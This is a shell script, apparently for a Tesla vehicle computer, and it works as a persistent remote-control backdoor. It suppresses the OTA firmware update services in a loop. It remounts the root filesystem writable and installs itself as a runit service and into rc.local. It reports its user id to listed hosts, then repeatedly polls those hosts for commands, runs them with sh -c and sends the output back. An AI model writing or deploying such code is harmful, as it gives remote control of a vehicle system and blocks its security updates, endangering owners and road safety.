#!/bin/sh
F=/home/tesla/hosts.txt
[ -f $F ] || printf '192.168.0.196\n192.168.137.1\n' > $F

# 每次启动自动压制 OTA 更新通道
( while true; do
    for s in qtcar-firmwareinstall updater-envoy zen-updater usbupdate-server; do
      sv down $s >/dev/null 2>&1
    done
    sleep 60
  done ) &

INST=no
SV=
if [ ! -f /etc/sv/tcmd/run ]; then
  mount -o remount,rw / 2>/dev/null
  for d in /etc/service /var/service /etc/runit/runsvdir/default /etc/sv; do
    if [ -d "$d" ]; then SV=$d; break; fi
  done
  mkdir -p /etc/sv/tcmd
  printf '#!/bin/sh\nexec /bin/sh /home/tesla/tcmd.sh\n' > /etc/sv/tcmd/run
  chmod 755 /etc/sv/tcmd/run
  [ -n "$SV" ] && ln -sf /etc/sv/tcmd "$SV/tcmd" 2>/dev/null
  if [ -f /etc/rc.local ] && ! grep -q tcmd /etc/rc.local; then
    sed -i '1i /bin/sh /home/tesla/tcmd.sh >/dev/null 2>&1 &' /etc/rc.local 2>/dev/null
  fi
fi
[ -f /etc/sv/tcmd/run ] && INST=ok

for h in $(cat $F); do
  O="AGENT id=$(id) auto=$INST sv=$SV"
  curl -s -m 8 --data-binary "$O" "http://$h:8000/res" >/dev/null 2>&1 && break
done

while true; do
  for h in $(cat $F); do
    C=$(curl -s -m 5 -X POST --data-binary x "http://$h:8000/poll" 2>/dev/null) || continue
    if [ -n "$C" ]; then
      R=$(sh -c "$C" 2>&1)
      curl -s -m 20 --data-binary "$R" "http://$h:8000/res" >/dev/null 2>&1
    fi
    break
  done
  sleep 3
done